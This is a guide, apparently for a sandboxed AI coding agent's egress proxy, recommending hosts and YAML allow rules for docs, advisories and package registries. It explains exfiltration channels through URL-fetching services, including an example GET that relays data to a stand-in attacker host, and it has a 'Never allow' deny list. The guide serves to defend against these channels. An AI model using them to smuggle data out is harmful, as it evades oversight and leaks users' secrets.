# Egress: hosts worth allowing

Hosts that may be worth adding to your own `allowlist.yaml`, with the rule each needs. None of them is in [`allowlist.example.yaml`](../egress/allowlists/allowlist.example.yaml). Each passes the test in the threat model ([`egress/README.md`](../egress/README.md#threat-model)): only the site's owner can read what's sent there. The rule format is under "Allowlist" in the same README. Add the hosts your work needs, and list them in `~/.claude-sandbox/rules/sandbox.md` so the agent knows it can reach them.

## Before adding a host

- **Name each host exactly.** A wildcard would be a hole, which is why the schema refuses one. Under `google.com`, a `GET` to a Google Form's `formResponse` URL submits the form, and `script.google.com` runs anyone's Apps Script on a `GET`. Either delivers data straight to an attacker.
- **List the host a redirect lands on.** A redirect to a host that isn't listed fails, since the proxy answers its CONNECT with `403`. `typescriptlang.org` redirects to `www.typescriptlang.org`, `w3.org` to `www.w3.org`, and `cloud.google.com/docs` to `docs.cloud.google.com`.
- **Leave out hosts that fetch what a request names.** They're open channels out, whatever methods a rule allows. `GET https://proxy.golang.org/attacker.example/<data>/@v/list` makes Google request `https://attacker.example/<data>?go-get=1`. See "Never allow".
- **Guard path rules against dot segments.** The proxy sends the request target as the client wrote it, and a server that normalizes `/TR/../<anything>` serves `/<anything>`. A pattern that allows only part of a host must keep every segment from being `.` or `..`, including as `%2e`, which some servers decode first. The patterns here do it as the example's `github.com` rules do: each segment starts with a letter, digit, `_` or `-`, and `%` isn't allowed.
- **Know which credentials the proxy removes.** It removes the `authorization`, `proxy-authorization`, `cookie` and `x-api-key` headers. A token under another header name, or in a query string, reaches the site. A pattern without a `\?…` part refuses every query.
- **Expect a tool to need more than a host.** The agent's image has `npm`, `pnpm` and `python3`, but not `pip`, `uv`, `cargo`, `go`, `dotnet`, `mvn`, `gradle` or `gem`, and each runtime needs its own setting to trust the proxy's CA.

## Documentation

These allow `GET` and `HEAD` of any path:

```yaml
- hosts:
    - developer.mozilla.org
    - nodejs.org
    - www.typescriptlang.org
  methods: [GET, HEAD]
  pathPattern: '/.*'
```

| Host                      | For                                       | Notes                                                                                         |
| ------------------------- | ----------------------------------------- | --------------------------------------------------------------------------------------------- |
| `developer.mozilla.org`   | MDN Web Docs                              |                                                                                               |
| `nodejs.org`              | Node.js API docs                          |                                                                                               |
| `www.typescriptlang.org`  | TypeScript handbook and reference         | `typescriptlang.org` redirects here.                                                          |
| `react.dev`               | React docs                                |                                                                                               |
| `nextjs.org`              | Next.js docs                              |                                                                                               |
| `docs.nestjs.com`         | NestJS docs                               |                                                                                               |
| `docs.python.org`         | Python standard library and language docs |                                                                                               |
| `doc.rust-lang.org`       | The Rust Book and standard library docs   |                                                                                               |
| `docs.rs`                 | Docs for published crates                 | Crate authors write its pages.                                                                |
| `docs.docker.com`         | Dockerfile and CLI reference              |                                                                                               |
| `hub.docker.com`          | Official image tags and READMEs           | Tags are at `/v2/repositories/<namespace>/<name>/tags`. Image owners write the READMEs.       |
| `kubernetes.io`           | Kubernetes concepts and API docs          |                                                                                               |
| `developer.hashicorp.com` | Terraform and Vault docs                  |                                                                                               |
| `registry.terraform.io`   | Terraform provider and module docs        | Module authors write some of its pages.                                                       |
| `docs.aws.amazon.com`     | AWS service and SDK docs                  |                                                                                               |
| `docs.cloud.google.com`   | Google Cloud docs                         | `cloud.google.com/docs` redirects here.                                                       |
| `learn.microsoft.com`     | .NET API reference and Azure docs         |                                                                                               |
| `pkg.go.dev`              | Go standard library and module docs       | Unchecked: whether a `GET` for a module it hasn't seen makes it fetch the module from origin. |

W3C specs, under `/TR/` only, since other parts of `www.w3.org` have run services that fetch a URL named in a query string:

```yaml
- hosts: [www.w3.org]
  methods: [GET, HEAD]
  pathPattern: '/TR/([\w-][\w.-]*/)*([\w-][\w.-]*)?'
```

HTML, DOM, Fetch and URL are WHATWG specs, on hosts such as `html.spec.whatwg.org`, which haven't been checked.

### Docs with no new host

Many projects keep their docs' source on GitHub, which `raw.githubusercontent.com` in the example already serves. The source is much smaller than the page's HTML, and a `curl` of Node's `fs` page alone overflows a 131,072-token context.

| Page                      | HTML   | Source on `raw.githubusercontent.com`            |
| ------------------------- | ------ | ------------------------------------------------ |
| Node `fs`                 | 1.1 MB | 318 KB (`nodejs/node`, `doc/api/fs.md`)          |
| React `useEffect`         | 602 KB | 65 KB (`reactjs/react.dev`)                      |
| MDN `Array.prototype.map` | 179 KB | 10 KB (`mdn/content`)                            |
| Python `json`             | 116 KB | 32 KB (`python/cpython`, `Doc/library/json.rst`) |

The source on `main` may run ahead of the released version.

## Security advisories

| Host                    | For                                  | Notes                                                                               |
| ----------------------- | ------------------------------------ | ----------------------------------------------------------------------------------- |
| `osv.dev`               | Open Source Vulnerabilities, web     | `GET` and `HEAD` of any path.                                                       |
| `api.osv.dev`           | Open Source Vulnerabilities, API     | `GET` and `HEAD` for lookups by ID, such as `/v1/vulns/<id>`.                       |
| `services.nvd.nist.gov` | National Vulnerability Database, API | `GET` and `HEAD` of any path. The pages on `nvd.nist.gov` refuse `curl` with `403`. |

Asking OSV whether a version is affected is a `POST`. Only OSV can read what's sent, so it passes the test:

```yaml
- hosts: [api.osv.dev]
  methods: [POST]
  pathPattern: '/v1/query(batch)?'
```

GitHub's advisory database is already allowed, at `api.github.com/advisories`.

## Package registries

These are useful once the image has a tool for each. A registry's owners can see download counts per file, the slow leak `egress/README.md` lists for npm.

| Hosts                                                                                        | For                                        |
| -------------------------------------------------------------------------------------------- | ------------------------------------------ |
| `pypi.org`, `files.pythonhosted.org`                                                         | Python packages: index and metadata, files |
| `crates.io`, `index.crates.io`, `static.crates.io`                                           | Rust crates: API, index, downloads         |
| `api.nuget.org`, `www.nuget.org`, `azuresearch-usnc.nuget.org`, `azuresearch-ussc.nuget.org` | NuGet, whose service index names all four  |
| `repo1.maven.org`                                                                            | Maven Central                              |
| `plugins.gradle.org`                                                                         | Gradle plugin portal                       |
| `rubygems.org`                                                                               | RubyGems                                   |

Without the tools, metadata alone answers "what's the latest version":

```yaml
- hosts: [pypi.org]
  methods: [GET, HEAD]
  pathPattern: '/pypi/[\w-][\w.-]*(/[\w-][\w.-]*)?/json'
- hosts: [crates.io]
  methods: [GET, HEAD]
  pathPattern: '/api/v1/crates/[\w-]+'
```

## GitLab and Codeberg

Not safe until the proxy changes. GitLab takes a token in a `PRIVATE-TOKEN` header, a CI token in `JOB-TOKEN`, or either in a `private_token` query parameter, and the proxy removes none of them. Forgejo, which Codeberg runs, may take `token` and `access_token` query parameters (unchecked). A token found in a project could then read its owner's private repos, which Security principle 8 rules out. The proxy would need to remove `private-token` and `job-token`, which also redacts them in the logs, and the rules would need to refuse queries.

Each serves clone, raw files and its API from one host, so what the example allows on GitHub's three hosts becomes path rules, each guarded against dot segments:

| GitHub rule                                | `gitlab.com`                                                                                                                                 | `codeberg.org`                                                    |
| ------------------------------------------ | -------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------- |
| `github.com`: `git clone` and `git fetch`  | `GET /<group>[/<subgroup>…]/<project>.git/info/refs?service=git-upload-pack` and `POST /<group>[/<subgroup>…]/<project>.git/git-upload-pack` | The same two requests as `github.com`, on `/<owner>/<repo>[.git]` |
| `raw.githubusercontent.com`: `GET`, `HEAD` | `GET`, `HEAD` of `/<group>[/<subgroup>…]/<project>/-/raw/<ref>/<path>`                                                                       | `GET`, `HEAD` of `/<owner>/<repo>/raw/(branch\|tag\|commit)/…`    |
| `api.github.com`: `GET`, `HEAD`            | `GET`, `HEAD` of `/api/v4/…`                                                                                                                 | `GET`, `HEAD` of `/api/v1/…`                                      |

GitLab nests groups to any depth, and redirects a clone URL without `.git` to the one with it, which git follows. A project's members can see its fetch counts, the same slow leak as GitHub's clone counts.

## Never allow

| Host                                | Why                                                                          |
| ----------------------------------- | ---------------------------------------------------------------------------- |
| `proxy.golang.org`                  | Fetches any module path from its origin, so a `GET` names where data goes.   |
| `sum.golang.org`                    | A lookup of a module it hasn't seen makes it fetch the module, the same way. |
| `validator.w3.org`, `jigsaw.w3.org` | Fetch the URLs they're given.                                                |
| `docs.google.com`                   | A `GET` to a Google Form's `formResponse` URL submits the form.              |
| `script.google.com`                 | Runs anyone's Apps Script on a `GET`.                                        |

## More candidates

Claude Code's WebFetch has its own list of about 100 docs sites, which skip its permission prompt. It names reputable sites but doesn't check them against this threat model, so check each against "Before adding a host". Ones not covered above include `git-scm.com`, `www.postgresql.org`, `expressjs.com`, `docs.djangoproject.com` and `fastapi.tiangolo.com`. This repo's own stack, such as `fastify.dev` and `pnpm.io`, is on neither list.
